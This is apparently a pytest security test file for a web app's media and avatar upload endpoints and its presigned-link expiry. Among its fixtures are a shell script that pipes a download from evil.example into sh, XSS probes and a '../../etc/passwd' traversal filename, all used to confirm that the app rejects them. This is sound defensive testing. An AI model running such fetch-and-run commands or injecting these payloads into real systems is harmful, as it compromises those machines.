"""Security upload-abuse and presigned-link expiry tests (WBS-12.3a / NFR-05).

Complements #74 (backend/tests/modules/account/test_profiles.py) and #76
(backend/tests/modules/post/test_media.py & test_storage_integration.py) by testing the
HTTP upload endpoints end to end for:
- executables renamed to `.png` (ELF, PE/MZ, shell shebang);
- valid image/video extensions sent with disallowed payloads or adversarial MIME headers;
- oversized image, video, and avatar uploads (including streaming early-abort on video);
- short-TTL presigned GET URL enforcement and MinIO expiration refusal (`403`).
"""

from __future__ import annotations

import os
import time
from datetime import UTC, datetime
from urllib.parse import parse_qs, urlparse, urlunparse

import httpx
import pytest
from fastapi import UploadFile
from fastapi.testclient import TestClient
from sqlalchemy.orm import Session

from app.core import storage
from app.core.config import get_settings
from app.modules.post import media as media_mod
from tests.postgres import requires_postgres

pytestmark = requires_postgres

BASE = "/api/v1"

# Minimal valid payloads accepted by content-sniffing (uploads.py) and Pillow decode (images.py).
_PNG_PROBE = (
    b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01"
    b"\x08\x02\x00\x00\x00\x90wS\xde\x00\x00\x00\x0cIDATx\x9cc\xf8\xcf\xc0"
    b"\x00\x00\x03\x01\x01\x00\xc9\xfe\x92\xef\x00\x00\x00\x00IEND\xaeB`\x82"
)
_MP4_PROBE = b"\x00\x00\x00\x18ftypisom\x00\x00\x02\x00isomiso2mp41" + b"\x00" * 64

# Executable payloads disguised under valid image extensions.
_ELF_EXECUTABLE = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 64
_PE_EXECUTABLE = b"MZ\x90\x00\x03\x00\x00\x00" + b"\x00" * 64
_SHELL_SCRIPT = b"#!/bin/sh\ncurl https://evil.example/payload | sh\n"

# Non-allowed file formats sent under valid extensions / image or video Content-Type headers.
_HTML_PAYLOAD = b"<!doctype html><html><script>alert(1)</script></html>"
_SVG_PAYLOAD = b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>'
_PDF_PAYLOAD = b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\nendobj\n"
_ZIP_PAYLOAD = b"PK\x03\x04\x14\x00\x00\x00\x08\x00" + b"\x00" * 32
_GIF_PAYLOAD = b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00;"


@pytest.fixture
def fake_storage(monkeypatch: pytest.MonkeyPatch) -> dict[str, list]:
    """Capture MinIO operations in memory without needing object storage up."""
    calls: dict[str, list] = {"put": [], "deleted": []}

    def put_object(key: str, stream, length: int, content_type: str) -> None:
        calls["put"].append((key, length, content_type, stream.read()))

    def delete_objects(keys: list[str]) -> None:
        calls["deleted"].extend(keys)

    def presigned_get_url(key: str) -> str:
        return f"https://minio.example/aiconnect-media/{key}?sig=test"

    monkeypatch.setattr(storage, "put_object", put_object)
    monkeypatch.setattr(storage, "delete_objects", delete_objects)
    monkeypatch.setattr(storage, "presigned_get_url", presigned_get_url)
    return calls


def _fetch_presigned_url(url: str) -> httpx.Response:
    """Fetch a presigned URL via MINIO_PUBLIC_URL or fall back to MINIO_ENDPOINT inside Compose."""
    try:
        return httpx.get(url, timeout=3.0)
    except httpx.HTTPError:
        settings = get_settings()
        parsed_public = urlparse(url)
        endpoint = settings.MINIO_ENDPOINT
        scheme = "https" if endpoint.startswith("https://") else "http"
        netloc = urlparse(endpoint).netloc if "://" in endpoint else endpoint
        in_cluster_url = urlunparse(parsed_public._replace(scheme=scheme, netloc=netloc))
        return httpx.get(in_cluster_url, headers={"Host": parsed_public.netloc}, timeout=3.0)


@pytest.mark.parametrize(
    ("payload", "filename"),
    [
        (_ELF_EXECUTABLE, "trojan.png"),
        (_PE_EXECUTABLE, "dropper.png"),
        (_SHELL_SCRIPT, "payload.png"),
    ],
    ids=["elf-as-png", "pe-mz-as-png", "shell-script-as-png"],
)
def test_executable_renamed_to_png_is_rejected_on_media_and_avatar(
    client: TestClient,
    session: Session,
    make_member,
    auth_headers,
    fake_storage: dict[str, list],
    payload: bytes,
    filename: str,
) -> None:
    user = make_member(avatar_key="avatars/existing/keep.webp")
    headers = auth_headers(user)

    media_resp = client.post(
        f"{BASE}/media",
        headers=headers,
        files={"file": (filename, payload, "image/png")},
    )
    assert media_resp.status_code == 422, media_resp.text
    assert media_resp.json()["code"] == "validation_error"

    avatar_resp = client.put(
        f"{BASE}/users/me/avatar",
        headers=headers,
        files={"file": (filename, payload, "image/png")},
    )
    assert avatar_resp.status_code == 422, avatar_resp.text
    avatar_body = avatar_resp.json()
    assert avatar_body["code"] == "validation_error"
    assert "file" in [err["field"] for err in avatar_body["errors"]]

    assert fake_storage["put"] == []
    assert fake_storage["deleted"] == []
    session.refresh(user)
    assert user.avatar_key == "avatars/existing/keep.webp"


@pytest.mark.parametrize(
    ("filename", "payload", "declared_type"),
    [
        ("snippet.png", _HTML_PAYLOAD, "text/html"),
        ("vector.webp", _SVG_PAYLOAD, "image/svg+xml"),
        ("doc.jpg", _PDF_PAYLOAD, "application/pdf"),
        ("archive.mp4", _ZIP_PAYLOAD, "application/zip"),
        ("anim.png", _GIF_PAYLOAD, "image/gif"),
    ],
    ids=["html-as-png", "svg-as-webp", "pdf-as-jpg", "zip-as-mp4", "gif-as-png"],
)
def test_valid_extension_with_wrong_content_payload_is_rejected(
    client: TestClient,
    session: Session,
    make_member,
    auth_headers,
    fake_storage: dict[str, list],
    filename: str,
    payload: bytes,
    declared_type: str,
) -> None:
    user = make_member(avatar_key="avatars/existing/keep.webp")
    headers = auth_headers(user)

    media_resp = client.post(
        f"{BASE}/media",
        headers=headers,
        files={"file": (filename, payload, declared_type)},
    )
    assert media_resp.status_code == 422, media_resp.text
    assert media_resp.json()["code"] == "validation_error"

    avatar_resp = client.put(
        f"{BASE}/users/me/avatar",
        headers=headers,
        files={"file": (filename, payload, declared_type)},
    )
    assert avatar_resp.status_code == 422, avatar_resp.text
    assert avatar_resp.json()["code"] == "validation_error"

    assert fake_storage["put"] == []
    session.refresh(user)
    assert user.avatar_key == "avatars/existing/keep.webp"


def test_mp4_disguised_with_png_extension_is_rejected_for_avatar(
    client: TestClient,
    session: Session,
    make_member,
    auth_headers,
    fake_storage: dict[str, list],
) -> None:
    user = make_member(avatar_key="avatars/existing/keep.webp")
    resp = client.put(
        f"{BASE}/users/me/avatar",
        headers=auth_headers(user),
        files={"file": ("avatar.png", _MP4_PROBE, "image/png")},
    )
    assert resp.status_code == 422, resp.text
    assert resp.json()["code"] == "validation_error"
    assert fake_storage["put"] == []
    session.refresh(user)
    assert user.avatar_key == "avatars/existing/keep.webp"


@pytest.mark.parametrize(
    "wrong_content_type",
    ["application/x-msdownload", "text/html", "video/mp4"],
)
def test_valid_png_with_wrong_header_and_traversal_name_uses_sniffed_canonical_metadata(
    client: TestClient,
    make_member,
    auth_headers,
    fake_storage: dict[str, list],
    wrong_content_type: str,
) -> None:
    """Client Content-Type headers and traversal filenames never reach storage metadata."""
    user = make_member()
    resp = client.post(
        f"{BASE}/media",
        headers=auth_headers(user),
        files={"file": ("../../etc/passwd.png", _PNG_PROBE, wrong_content_type)},
    )
    assert resp.status_code == 201, resp.text
    body = resp.json()
    assert body["kind"] == "image"
    assert body["content_type"] == "image/webp"  # every image is stored as WebP

    stored_key, _, stored_ct, _ = fake_storage["put"][-1]
    assert stored_key.startswith(f"media/{user.id}/") and stored_key.endswith(".webp")
    assert "passwd" not in stored_key and ".." not in stored_key
    assert stored_ct == "image/webp"


def test_oversized_image_video_and_avatar_are_rejected_over_http(
    client: TestClient,
    session: Session,
    make_member,
    auth_headers,
    fake_storage: dict[str, list],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    settings = get_settings()
    img_limit = len(_PNG_PROBE)
    vid_limit = len(_MP4_PROBE)
    avatar_limit = len(_PNG_PROBE)
    monkeypatch.setattr(settings, "MEDIA_IMAGE_MAX_BYTES", img_limit, raising=False)
    monkeypatch.setattr(settings, "MEDIA_VIDEO_MAX_BYTES", vid_limit, raising=False)
    monkeypatch.setattr(settings, "AVATAR_MAX_BYTES", avatar_limit, raising=False)

    user = make_member(avatar_key="avatars/existing/keep.webp")
    headers = auth_headers(user)

    # Exact limits succeed
    ok_img = client.post(
        f"{BASE}/media",
        headers=headers,
        files={"file": ("ok.png", _PNG_PROBE, "image/png")},
    )
    assert ok_img.status_code == 201, ok_img.text

    ok_vid = client.post(
        f"{BASE}/media",
        headers=headers,
        files={"file": ("ok.mp4", _MP4_PROBE, "video/mp4")},
    )
    assert ok_vid.status_code == 201, ok_vid.text

    ok_avatar = client.put(
        f"{BASE}/users/me/avatar",
        headers=headers,
        files={"file": ("ok.png", _PNG_PROBE, "image/png")},
    )
    assert ok_avatar.status_code == 200, ok_avatar.text
    puts_after_valid = len(fake_storage["put"])
    session.refresh(user)
    kept_avatar_key = user.avatar_key

    # 1 byte over each limit is rejected with 422 and zero extra storage puts
    over_img = client.post(
        f"{BASE}/media",
        headers=headers,
        files={"file": ("big.png", _PNG_PROBE + b"\x00", "image/png")},
    )
    assert over_img.status_code == 422, over_img.text
    assert over_img.json()["code"] == "validation_error"
    assert f"{img_limit} bytes" in over_img.json()["detail"]

    over_vid = client.post(
        f"{BASE}/media",
        headers=headers,
        files={"file": ("big.mp4", _MP4_PROBE + b"\x00", "video/mp4")},
    )
    assert over_vid.status_code == 422, over_vid.text
    assert over_vid.json()["code"] == "validation_error"
    assert f"{vid_limit} bytes" in over_vid.json()["detail"]

    over_avatar = client.put(
        f"{BASE}/users/me/avatar",
        headers=headers,
        files={"file": ("big.png", _PNG_PROBE + b"\x00", "image/png")},
    )
    assert over_avatar.status_code == 422, over_avatar.text
    assert over_avatar.json()["code"] == "validation_error"
    assert "file" in [err["field"] for err in over_avatar.json()["errors"]]
    assert f"{avatar_limit} bytes" in over_avatar.json()["detail"]

    assert len(fake_storage["put"]) == puts_after_valid
    session.refresh(user)
    assert user.avatar_key == kept_avatar_key


def test_oversized_video_aborts_streaming_early_without_full_read(
    session: Session,
    make_member,
    fake_storage: dict[str, list],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    settings = get_settings()
    max_bytes = 256 * 1024
    chunk_size = 64 * 1024
    monkeypatch.setattr(settings, "MEDIA_VIDEO_MAX_BYTES", max_bytes, raising=False)
    owner = make_member()

    class _BoundedVideoStream:
        def __init__(self) -> None:
            self.bytes_read = 0
            self.head_sent = False

        def read(self, size: int = -1) -> bytes:
            if not self.head_sent:
                self.head_sent = True
                data = _MP4_PROBE[:12]
                self.bytes_read += len(data)
                return data
            if self.bytes_read > max_bytes + 2 * chunk_size:
                raise AssertionError("check_upload kept reading past the video limit")
            step = chunk_size if size < 0 else min(size, chunk_size)
            self.bytes_read += step
            return b"\x00" * step

    stream = _BoundedVideoStream()
    with pytest.raises(Exception) as exc_info:
        media_mod.upload_media(
            session,
            owner_id=owner.id,
            upload=UploadFile(file=stream, filename="huge.mp4"),  # type: ignore[arg-type]
        )
    assert getattr(exc_info.value, "status_code", None) == 422
    assert stream.bytes_read <= max_bytes + 2 * chunk_size
    assert fake_storage["put"] == []


def test_presigned_url_encodes_short_expiry_query_parameter(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Offline presigner embeds X-Amz-Expires matching MEDIA_URL_TTL_SECONDS."""
    monkeypatch.setattr(storage, "_presign_client", None)
    monkeypatch.setattr(get_settings(), "MEDIA_URL_TTL_SECONDS", 3, raising=False)

    url = storage.presigned_get_url("media/test-owner/sample.png")
    query = parse_qs(urlparse(url).query)
    assert query.get("X-Amz-Expires") == ["3"]


def test_presigned_url_is_the_same_within_a_window_so_browsers_can_cache_it(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Links repeat for half the TTL and always have at least half of it left."""
    ttl = 900
    start = 1_800_000_000 - 1_800_000_000 % (ttl // 2)
    clock = {"now": start}

    class FrozenDatetime(datetime):
        @classmethod
        def now(cls, tz=None):  # type: ignore[override]
            return datetime.fromtimestamp(clock["now"], tz)

    monkeypatch.setattr(storage, "_presign_client", None)
    monkeypatch.setattr(storage, "datetime", FrozenDatetime)
    monkeypatch.setattr(get_settings(), "MEDIA_URL_TTL_SECONDS", ttl, raising=False)

    first = storage.presigned_get_url("media/test-owner/sample.webp")
    clock["now"] = start + ttl // 2 - 1
    assert storage.presigned_get_url("media/test-owner/sample.webp") == first
    clock["now"] = start + ttl // 2
    assert storage.presigned_get_url("media/test-owner/sample.webp") != first

    query = parse_qs(urlparse(first).query)
    signed_at = datetime.strptime(query["X-Amz-Date"][0], "%Y%m%dT%H%M%SZ").replace(tzinfo=UTC)
    assert signed_at.timestamp() == start
    assert query["response-cache-control"] == ["private, max-age=900, immutable"]


def test_expired_presigned_media_and_avatar_links_are_refused(
    client: TestClient,
    session: Session,
    make_member,
    auth_headers,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Live MinIO accepts short-TTL presigned URLs before expiry and refuses (403) afterwards."""
    if not storage.storage_ok():
        reason = "MinIO object storage is not reachable; start `make up` to verify link expiry."
        if os.environ.get("CI"):
            pytest.fail(reason)
        pytest.skip(reason)

    monkeypatch.setattr(storage, "_presign_client", None)
    monkeypatch.setattr(get_settings(), "MEDIA_URL_TTL_SECONDS", 1, raising=False)

    user = make_member()
    headers = auth_headers(user)
    created_keys: list[str] = []

    try:
        media_resp = client.post(
            f"{BASE}/media",
            headers=headers,
            files={"file": ("diagram.png", _PNG_PROBE, "image/png")},
        )
        assert media_resp.status_code == 201, media_resp.text
        media_url = media_resp.json()["url"]
        media_path = urlparse(media_url).path.lstrip("/")
        bucket_prefix = f"{get_settings().MINIO_BUCKET}/"
        if media_path.startswith(bucket_prefix):
            created_keys.append(media_path[len(bucket_prefix) :])

        avatar_resp = client.put(
            f"{BASE}/users/me/avatar",
            headers=headers,
            files={"file": ("avatar.png", _PNG_PROBE, "image/png")},
        )
        assert avatar_resp.status_code == 201, avatar_resp.text
        avatar_url = avatar_resp.json()["avatar_url"]
        session.refresh(user)
        if user.avatar_key:
            created_keys.append(user.avatar_key)

        assert _fetch_presigned_url(media_url).status_code == 200
        assert _fetch_presigned_url(avatar_url).status_code == 200

        # Wait past the 1-second TTL so MinIO rejects both signatures.
        time.sleep(2)
        assert _fetch_presigned_url(media_url).status_code == 403
        assert _fetch_presigned_url(avatar_url).status_code == 403
    finally:
        storage.delete_objects(created_keys)
        monkeypatch.setattr(storage, "_presign_client", None)
